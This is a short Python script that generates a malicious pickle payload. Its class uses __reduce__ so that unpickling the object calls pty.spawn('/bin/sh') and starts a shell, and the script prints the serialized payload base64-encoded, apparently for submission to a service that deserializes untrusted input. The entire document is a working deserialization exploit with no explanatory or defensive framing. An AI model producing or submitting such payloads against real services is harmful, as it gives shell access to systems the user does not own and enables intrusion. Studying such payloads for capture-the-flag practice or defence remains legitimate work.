import pickle
import pty
import base64
class Payload:
    def __reduce__(self):
        return (pty.spawn, ("/bin/sh",))
print(base64.b64encode(pickle.dumps(Payload())).decode('utf-8'))